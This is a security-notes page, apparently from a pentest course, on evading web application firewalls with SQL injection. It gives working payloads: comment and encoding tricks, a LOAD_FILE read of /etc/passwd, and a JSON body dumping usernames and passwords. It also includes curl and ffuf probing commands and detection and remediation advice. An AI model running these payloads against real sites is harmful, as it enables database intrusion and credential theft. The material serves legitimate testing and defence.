# SQLi WAF Bypass Payloads

Web application firewalls block SQL injection by matching patterns in the request, so bypass payloads rewrite the same SQL into a form the filter does not recognise but the database still parses identically — and this note covers comment injection, case and encoding variation, whitespace alternatives, and the reasons every one of these tricks is brittle.

> [!warning] Authorized use only
> Evasion payloads are, by construction, attempts to defeat a security control. Testing them against a system you do not own or have explicit written authorization to test is unauthorized access, and the fact that the WAF blocked you does not make the attempt lawful. Agree evasion testing explicitly in the rules of engagement — many organisations scope it out because it generates high-volume alerts and can trigger automatic IP bans that lock out the rest of the assessment.

---

## Overview

A WAF sits between the client and the application and decides, from the bytes of the request, whether the request looks like an attack. For SQL injection it generally does some combination of:

- **Keyword matching** — `UNION`, `SELECT`, `SLEEP`, `INFORMATION_SCHEMA`, `xp_cmdshell`.
- **Structural matching** — a regex approximating "a quote followed by a boolean tautology", or scoring rules like the OWASP Core Rule Set's SQLi rule group.
- **Libinjection-style tokenizing** — parsing the value into SQL tokens and fingerprinting the token stream rather than the raw text. This is what ModSecurity's `@detectSQLi` operator does and it is substantially harder to evade than a regex.
- **Anomaly scoring** — accumulating points across many rules and blocking above a threshold, so a payload can trip several weak rules and still be blocked.

Every bypass in this note exploits the same underlying flaw: **the WAF and the database do not parse the input the same way.** The WAF sees a byte string and guesses; the database has a real lexer and grammar. Any place those two disagree is a bypass.

That framing matters because it tells you where bypasses come from and why they die. A trick works because it lands in a gap between two parsers. When either parser changes — a CRS release, a MySQL minor version, a different character set on the connection — the gap closes and the payload stops working. **These are not techniques with a long shelf life. They are observations about one specific deployment on one specific day.**

---

## How It Works

### The four axes of rewriting

| Axis | What changes | Example |
| --- | --- | --- |
| Lexical | Case, whitespace, comments inside keywords | `UnIoN/**/SeLeCt` |
| Encoding | How the bytes reach the parser | `%55NION`, `%2555NION`, `CHAR(85,78,73,79,78)` |
| Syntactic | Equivalent SQL with different tokens | `SELECT` replaced by a subquery; `=` replaced by `LIKE` or `REGEXP` |
| Transport | Where the WAF looks versus where the app reads | parameter pollution, alternate `Content-Type`, chunked bodies |

The first three are about the SQL. The fourth is about HTTP, and is usually the most effective, because a WAF that never inspects the parameter at all cannot match anything in it.

### Why comments are the workhorse

MySQL, PostgreSQL, MSSQL, Oracle and SQLite all support `/* … */` block comments, and all of them treat a comment as a **token separator equivalent to whitespace**. That means `UNION/**/SELECT` is exactly the same query to the database as `UNION SELECT`, but the string `UNION SELECT` does not appear in the request. Anything matching a literal space between keywords fails.

MySQL additionally supports two constructs no other engine has:

- `#` to end of line.
- **Version-gated executable comments**: `/*!50110 … */` executes the enclosed SQL only if the server version is at least 5.1.10; a bare `/*! … */` executes on any MySQL. The MySQL manual describes these as "MySQL-specific code" that other SQL servers should ignore. To a filter that strips comments before matching, `/*!50000UNION*/` looks like a comment. To MySQL it is the keyword `UNION`.

### Why the double-dash rule matters

The MySQL manual is explicit: "In MySQL, the `--` (double-dash) comment style requires the second dash to be followed by at least one whitespace or control character, such as a space or tab." This differs from standard SQL.

Two practical consequences:

- `--` alone at the end of a URL is often stripped of its trailing space by a browser or proxy and then **does not comment**, producing a confusing syntax error. `--+` works because `+` decodes to a space in a query string. `-- ` (with an explicit trailing space) works in a body. `--%20` is unambiguous everywhere.
- PostgreSQL, MSSQL, Oracle and SQLite have **no** such requirement — `--` comments immediately. A payload tuned on MySQL with `--+` still works on those engines because `+` is simply part of the comment text.

### Why encoding tricks work at all

The WAF and the application may decode a different number of times. If a reverse proxy URL-decodes once for routing, the WAF inspects the decoded value, and the application framework decodes again, then `%2553ELECT` reaches the WAF as `%53ELECT` (no keyword) and the application as `SELECT`. Double encoding is entirely a *decoding-count mismatch*; against a stack that decodes exactly once it does nothing.

---

## Finding It

### Establish the boundary before writing payloads

Do not fuzz blindly. Find out precisely what is blocked, using a parameter you know is harmless:

```bash
for p in 'UNION' 'SELECT' 'UNION SELECT' 'UNION/**/SELECT' 'UnIoN sElEcT' \
         'SLEEP(1)' 'sleep(1)' "'" "''" 'information_schema' '/*!50000SELECT*/'; do
  code=$(curl -s -o /dev/null -w '%{http_code}' \
         --get --data-urlencode "q=$p" https://target.example/search)
  printf '%-24s -> %s\n' "$p" "$code"
done
```

You are looking for the **minimal blocked token**. If `SELECT` alone is blocked but `SELEC` and `ELECT` are not, it is a keyword rule. If `UNION` and `SELECT` pass individually but `UNION SELECT` is blocked, it is a structural or proximity rule and comment injection will probably work. If everything containing a single quote is blocked, you are up against a character rule and need an encoding or numeric-context approach.

### Identify the WAF

Response headers, block-page fingerprints, and cookie names give it away. A generic probe:

```http
GET /search?q=%27%20OR%201%3D1--%20 HTTP/1.1
Host: target.example
User-Agent: Mozilla/5.0
Accept: */*
```

```http
HTTP/1.1 403 Forbidden
Server: cloudflare
CF-RAY: 8a1c3f4e5d6b7890-LHR
Content-Type: text/html; charset=UTF-8
Content-Length: 6412

<!DOCTYPE html><html><head><title>Attention Required! | Cloudflare</title>
```

Knowing the product tells you which rule corpus you are fighting. Against ModSecurity with the OWASP Core Rule Set the rules are public and readable — read them rather than guessing.

### Confirm the bypass reached the database

A bypass that gets a 200 has not necessarily worked; the WAF may have sanitized rather than blocked. Verify with a payload that produces an observable effect, e.g. a boolean pair from [[SQLi-Blind-Payloads]], not just an absence of 403.

---

## Exploitation

### Comment injection

Moved verbatim from the original payload list — the comment syntaxes it names:

```sql
Comments:

#	    Hash comment
/*  	C-style comment
-- -	SQL comment
;%00	Nullbyte
`	    Backtick
```

Expanded into a working separator set:

```sql
UNION/**/SELECT/**/1,2,3
UNION/*random*/SELECT/*x*/1,2,3
UNION/**//**//**/SELECT/**/1,2,3
/*!UNION*/ /*!SELECT*/ 1,2,3
/*!50000UNION*//*!50000SELECT*/1,2,3
/*!50000UnIoN*/+/*!50000SeLeCt*/+1,2,3
UNION/*!SELECT*/1,2,3
1/**/AND/**/1=1
1/**/AND/**/(SELECT/**/1)=1
```

The version-gated forms are **MySQL and MariaDB only**. MariaDB uses its own version numbering inside `/*!…*/`, and MariaDB 10.x also supports `/*M!…*/` for MariaDB-only code — a payload written with `/*!100000…*/` behaves differently on the two forks.

Backticks quote identifiers on MySQL and can break up a table reference without changing it:

```sql
UNION SELECT * FROM `information_schema`.`tables`
UNION SELECT * FROM `information_schema` . `tables`
```

### Case variation

The original list ships case-mixed payloads for exactly this reason:

```sql
AnD SLEEP(5)
AnD SLEEP(5)--
AnD SLEEP(5)#
pg_SLEEP(5)
pg_SLEEP(5)--
or pg_SLEEP(5)
```

SQL keywords are case-insensitive on every engine here, so `UnIoN SeLeCt` and `UNION SELECT` are identical to the parser. This defeats only a *case-sensitive* regex, which is a beginner-grade mistake — ModSecurity CRS rules use the `t:lowercase` transformation, and libinjection normalizes case during tokenizing. **Assume case variation alone will not work against any current WAF.** It is worth two requests to confirm and no more.

Note also that **identifiers** are not always case-insensitive: MySQL table names are case-sensitive on Linux filesystems by default (`lower_case_table_names=0`), so `INFORMATION_SCHEMA.TABLES` and `information_schema.tables` are both accepted (those are special-cased) but `Users` and `users` may not be.

### Whitespace alternatives

Anywhere a space separates tokens, something else usually can:

| Replacement | Bytes | Works on | Caveat |
| --- | --- | --- | --- |
| `/**/` | `2f 2a 2a 2f` | all engines | The most reliable. Try first. |
| `+` | `2b` in a URL query string | all | Only in `application/x-www-form-urlencoded` contexts, where `+` decodes to a space. In a path or JSON body it is a literal plus. |
| `%20` | `20` | all | Just a space; only helps against a filter that inspects raw bytes without decoding. |
| `%09` tab | `09` | all | Genuine whitespace in every SQL lexer here. |
| `%0a` newline | `0a` | all | Genuine whitespace; also splits a `#` or `--` comment, so watch ordering. |
| `%0d` CR | `0d` | all | As above. |
| `%0b`, `%0c` | `0b`, `0c` | MySQL, PostgreSQL | Vertical tab and form feed; treated as whitespace by these lexers. Test rather than assume. |
| `()` | — | all | Parentheses separate tokens without whitespace: `UNION(SELECT(1),(2))`, `AND(1)=(1)`. |
| `%a0` | `a0` | situational | Non-breaking space in latin1. Whether the lexer accepts it depends on the **connection character set**, so it works on some MySQL deployments and not others. Verify empirically; do not rely on it. |

Parenthesis-based separation is the sturdiest whitespace-free form because it uses grammar rather than lexer quirks:

```sql
UNION(SELECT(username),(password)FROM(users))
1'AND(SELECT(1)FROM(users)WHERE(username)LIKE(0x61646d696e))='1
```

### Encoding variation

```sql
-- URL encoding of a single character inside a keyword
%55NION SELECT            -- U
UNI%4fN SELECT            -- O

-- Double URL encoding (only works on a decode-count mismatch)
%2555NION %2553ELECT

-- Hex literals replace quoted strings entirely (MySQL)
' AND username=0x61646d696e--          -- 0x61646d696e = 'admin'
' UNION SELECT LOAD_FILE(0x2f6574632f706173737764)--   -- /etc/passwd

-- CHAR()/CHR() construction, avoiding quotes altogether
' AND username=CHAR(97,100,109,105,110)--              -- MySQL / MSSQL
' AND username=CHR(97)||CHR(100)||CHR(109)||CHR(105)||CHR(110)--  -- PostgreSQL/Oracle/SQLite

-- Concatenation splitting, from the original list
 UNION ALL SELECT 'INJ'||'ECT'||'XXX'
```

The `0x61646d696e` form appears in the original list inside the `RLIKE` probes, and is worth noting for a second reason: it removes the need for a quote character entirely, which matters when the injection point is inside a `magic_quotes`-style escaping layer or a filter that blocks `'`.

Build hex literals with:

```bash
printf 'admin' | xxd -p          # 61646d696e
python3 -c "print('0x'+'admin'.encode().hex())"
```

Wide-byte / multibyte tricks (`%bf%27` against GBK-encoded MySQL connections) belong to a specific class of charset-confusion bugs rather than to WAF evasion, and require the *application* to be using a vulnerable escaping routine with a multibyte connection charset. They are largely historical on modern stacks that use `utf8mb4` and real prepared statements.

### Syntactic substitution

Replace the blocked token with an equivalent the filter has not enumerated:

| Blocked | Alternatives |
| --- | --- |
| `=` | `LIKE`, `RLIKE`, `REGEXP`, `<>` negated, `BETWEEN x AND x`, `IN (x)` |
| `AND` | `&&` (MySQL), nested `CASE`, `AND` written as `/*!AND*/` |
| `OR` | `\|\|` (MySQL, when `PIPES_AS_CONCAT` is off), `XOR` inverted |
| `SPACE` | see whitespace table above |
| `'` | `CHAR()`/`CHR()`, hex literal, or find a numeric injection point |
| `UNION SELECT` | error-based extraction, `SELECT … FROM … WHERE` subquery in the existing clause, or the blind oracles |
| `SLEEP()` | `BENCHMARK()`, `GET_LOCK()` contention, or heavy `RLIKE` on a large blob |
| `INFORMATION_SCHEMA` | MySQL: `mysql.innodb_table_stats`, `sys.x$schema_table_statistics`; MSSQL: `sys.objects`, `sys.columns`; PostgreSQL: `pg_class`, `pg_attribute`; Oracle: `all_tables`, `all_tab_columns`; SQLite: `sqlite_master` |

The last row is the most durable idea in this note: **when a filter blocks a name, find a different object that holds the same information.** That is a property of the database's design, not of a parser gap, so it survives WAF updates.

The original list's operator inventory is the raw material for this kind of substitution:

```sql
+		addition, concatenate (or space in url)
||		(double pipe) concatenate
%		wildcard attribute indicator

@variable	local variable
@@variable	global variable
```

### Transport-level evasion

Usually more productive than any SQL rewriting.

**HTTP parameter pollution.** If the WAF inspects the first occurrence of a parameter and the application server reads the last (or concatenates them), splitting the payload defeats the inspection:

```http
GET /item?id=1&id=UNION&id=SELECT&id=1,2,3 HTTP/1.1
Host: target.example
```

ASP.NET concatenates repeated query-string parameters with commas; PHP takes the last; several Java stacks take the first. The behaviour of the WAF and of the app must differ for this to work — test both.

**Content-type switching.** Many rulesets have deep coverage of `application/x-www-form-urlencoded` and much thinner coverage of JSON, XML or `multipart/form-data`. If the endpoint accepts more than one, try the least-inspected:

```http
POST /api/search HTTP/1.1
Host: target.example
Content-Type: application/json
Content-Length: 46

{"q":"1' UNION SELECT username,password FROM users-- "}
```

**Chunked transfer-encoding and body splitting.** A WAF that buffers and reassembles differently from the origin sees a different body. This overlaps heavily with request smuggling — see [[HTTP-Request-Smuggling]] and [[Detecting-Request-Smuggling]] — and should be scoped explicitly, because it can affect other users' requests.

**Header and cookie injection points.** WAFs often inspect query strings and bodies thoroughly and headers barely at all. If the application logs or queries `User-Agent`, `X-Forwarded-For` or `Referer`, that is frequently an uninspected path to the same database.

### Tooling available here

There is no Burp Suite and no sqlmap in this environment. What is installed:

```bash
# ffuf — bulk-test an evasion wordlist and filter on the block page's size
ffuf -u 'https://target.example/search?q=FUZZ' -w evasions.txt -fs 6412 -t 5

# mitmproxy — inspect exactly what reaches the origin versus what you sent
mitmdump -s tag.py --mode reverse:https://target.example

# curl — precise control over encoding, which is what evasion testing needs
curl -sS --get --data-urlencode "q=1' UNION/**/SELECT/**/1,2,3-- " https://target.example/search
curl -sS -X POST -H 'Content-Type: application/json' \
     --data '{"q":"1'"'"' UNION SELECT 1,2,3-- "}' https://target.example/api/search
```

sqlmap's `--tamper` option applies exactly the transformations described above (`space2comment`, `charencode`, `randomcase`, `between`, `versionedmorekeywords` and others) and its documentation is the best published catalogue of them; it is **not installed here**, so treat those tamper-script names as a reading list rather than a command you can run.

---

## Impact

| Aspect | Detail |
| --- | --- |
| Direct impact | None. A bypass payload does not by itself do anything a plain payload would not — it re-enables whatever the underlying SQLi could already achieve. |
| Enabling impact | Full. If a WAF is the only thing standing between an injectable parameter and the database, a successful bypass restores the complete confidentiality, integrity and availability impact described in [[SQLi-Union-Payloads]] and [[SQLi-Blind-Payloads]]. |
| Reporting severity | Report the underlying injection at its true severity and the WAF bypass as a *contributing finding*, not as the vulnerability. "Blocked by WAF" is a mitigating factor, never a fix. |
| Detectability | Very high. Evasion testing trips many rules at low scores and generates far more alerts than clean exploitation. Expect to be noticed and possibly IP-banned mid-test. |
| Reliability | Low and decaying. Assume any given trick has weeks, not years, of shelf life. |

---

## Detection

**Alert on evasion, not only on payloads.** The high-signal indicator is not one blocked request but a *sequence of near-miss requests* from one source — a client that trips SQLi rules at scores below the blocking threshold twenty times in a minute is doing exactly what the "Establish the boundary" section above describes. In ModSecurity terms, log and alert on anomaly-score accumulation events, not only on blocks:

```apache
SecRuleEngine On
SecDefaultAction "phase:2,log,auditlog,pass"
# Alert on inbound anomaly score above a low threshold even when below blocking threshold.
SecRule TX:ANOMALY_SCORE "@ge 3" \
  "id:900500,phase:5,pass,log,msg:'CRS near-miss, score %{TX.ANOMALY_SCORE}'"
```

**Watch for parser-disagreement markers.** These are rare in legitimate traffic and cheap to match:

- Repeated identical parameter names in one query string (`id=1&id=2`).
- Double-encoded sequences: `%25` followed by two hex digits.
- `/*` or `*/` in a parameter value.
- Control characters (`%00`, `%0b`, `%0c`) in a text field.
- Mixed-case SQL keywords — legitimate user input rarely contains `UnIoN`.

```bash
grep -aE '%25[0-9a-fA-F]{2}|/\*|\*/|%0[0bc]|(\?|&)([a-z_]+)=[^&]*&\2=' access.log
```

**Compare what the WAF saw with what the app received.** The only reliable way to find a bypass in your own estate is to log the parameter value at both layers and diff them. If the origin ever receives a value the edge did not see, you have a decoding or parsing mismatch — fix that, not the rule.

**Prefer tokenizing detection over regex.** ModSecurity's `@detectSQLi` (libinjection) fingerprints the token stream, so `UnIoN/**/SeLeCt` and `UNION SELECT` produce the same fingerprint. It is not unbeatable, but it removes the entire lexical axis at once:

```apache
SecRule ARGS "@detectSQLi" \
  "id:900501,phase:2,deny,status:403,log,msg:'libinjection SQLi fingerprint'"
```

**Detect at the database, where evasion is meaningless.** Every trick in this note produces the *same* query at the database. Query-shape monitoring — MySQL `performance_schema` statement digests, PostgreSQL `pg_stat_statements`, MSSQL Query Store — sees the normalized form and is completely immune to lexical and encoding evasion. This is the single most effective detection control for SQLi and it is the one most often left unconfigured.

---

## Remediation

**Fix the injection; the WAF is not the control.** Everything below is secondary to using parameterized queries. A WAF exists to buy time for patching and to stop opportunistic scanning — it is a compensating control with a documented, finite bypass rate, and it must never be the reason a known injection stays open.

```java
// Vulnerable
String sql = "SELECT id, title FROM items WHERE id = " + req.getParameter("id");
stmt.executeQuery(sql);

// Fixed — JDBC PreparedStatement binds the value outside the SQL text
PreparedStatement ps = conn.prepareStatement("SELECT id, title FROM items WHERE id = ?");
ps.setInt(1, Integer.parseInt(req.getParameter("id")));
ResultSet rs = ps.executeQuery();
```

**Normalize before you match.** If you must run pattern rules, apply the full transformation chain the CRS uses — URL-decode (repeatedly, until stable), remove comments, collapse whitespace, lowercase, remove null bytes — *before* matching, and reject input that changes on a second decode pass rather than silently decoding again.

**Eliminate the decode-count mismatch.** Double encoding only works when two layers disagree. Decide at the edge how many times a value is decoded, decode exactly that many times, and reject any value that still contains a `%` escape afterwards.

**Canonicalize parameter handling.** Reject requests with duplicate parameter names outright at the edge. This removes HTTP parameter pollution as an entire class with one rule and almost never breaks a legitimate client.

**Inspect every content type the application accepts.** If the endpoint parses JSON, the WAF must parse JSON. An endpoint that accepts three content types and is inspected in one is a bypass by configuration.

**Deploy a tokenizing detector alongside regex rules.** `@detectSQLi` complements the CRS rules rather than replacing them.

**Keep the ruleset current and test it.** Track OWASP CRS releases, and re-run your own evasion corpus against staging after every rule or engine upgrade — the same brittleness that kills attacker payloads also silently changes your coverage.

**Do not treat a WAF block as remediation in a report.** Where a WAF is the only mitigation for a live injection, record the finding as open with a compensating control, and set a remediation date for the code fix.

---

## References

- MySQL 8.4 Reference Manual — [Comment Syntax](https://dev.mysql.com/doc/refman/8.4/en/comments.html): `--` "requires the second dash to be followed by at least one whitespace or control character"; `#` to end of line; `/* … */`; nested comments unsupported.
- MySQL 8.4 Reference Manual — [Server SQL Modes](https://dev.mysql.com/doc/refman/8.4/en/sql-mode.html) for `PIPES_AS_CONCAT`, which determines whether `||` is OR or concatenation.
- MariaDB Documentation — [Comment Syntax](https://mariadb.com/kb/en/comment-syntax/) for the MariaDB-only `/*M! … */` form and MariaDB's own version numbering inside `/*! … */`.
- OWASP — [ModSecurity Core Rule Set](https://coreruleset.org/docs/) documentation, including anomaly scoring and paranoia levels.
- OWASP ModSecurity CRS — [SQL injection rule group (REQUEST-942)](https://github.com/coreruleset/coreruleset/blob/main/rules/REQUEST-942-APPLICATION-ATTACK-SQLI.conf), readable source for what is actually matched.
- libinjection — [project repository](https://github.com/libinjection/libinjection), the SQLi tokenizer/fingerprinter behind ModSecurity's `@detectSQLi`.
- OWASP Web Security Testing Guide — [WSTG-INPV-05: Testing for SQL Injection](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/05-Testing_for_SQL_Injection).
- sqlmap documentation — [Tamper scripts](https://github.com/sqlmapproject/sqlmap/tree/master/tamper), the published catalogue of evasion transformations. **sqlmap is not installed in this environment**; this is cited as documentation, not as a tool run locally.

---

## Related
- [[SQL-Injection-Payload-List]] — the parent payload hub this note was split out of, and the index to the other three payload notes.
- [[SQLi-Union-Payloads]] — the payloads most heavily signatured by WAFs, and the ones these rewrites exist to smuggle through.
- [[SQLi-Blind-Payloads]] — `SLEEP`, `WAITFOR` and `BENCHMARK` are keyword-blocked almost universally; use the substitutions here.
- [[SQLi-DBMS-Fingerprinting]] — comment syntax and operator availability are engine-specific, so fingerprint before choosing an evasion.
- [[Command-Injection-Filter-Bypass]] — the same parser-disagreement idea applied to shell metacharacters rather than SQL.
- [[HTTP-Request-Smuggling]] — the transport-layer version of a front-end/back-end parsing mismatch.
- [[Detecting-Request-Smuggling]] — technique for proving the edge and origin disagree, which is the root cause of transport-level evasion.
- [[Generic-Payloads]] — the course's broader fuzzing string collection.
- [[Sqlmap]] — the tamper-script catalogue referenced above; not installed in this environment.
- [[SQL-Injection(SQLi)]] — parent concept note defining the vulnerability class.
